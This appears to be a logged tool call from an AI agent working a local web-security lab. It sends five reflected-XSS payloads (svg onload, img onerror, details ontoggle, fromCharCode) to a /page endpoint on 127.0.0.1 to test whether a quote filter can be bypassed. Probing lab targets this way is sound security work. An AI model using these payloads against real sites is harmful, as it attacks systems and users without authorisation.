# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 检查响应中payload是否完整保留且未被引号包裹","directly_call_identifier":"xss_bypass_quote_filter_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32809","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"XSS","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=\"\u003e\u003csvg/onload=alert(/XSS/)\u003e\n/page?name=\"\u003e\u003csvg/onload=alert(String.fromCharCode(88,83,83))\u003e\n/page?name=\"\u003e\u003cimg/src=x onerror=alert(/XSS/)\u003e\n/page?name=\u003csvg/onload=alert(document.domain)\u003e\n/page?name=\"\u003e\u003cdetails/open/ontoggle=alert(/XSS/)\u003e\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":0,"timeout":10}}
```

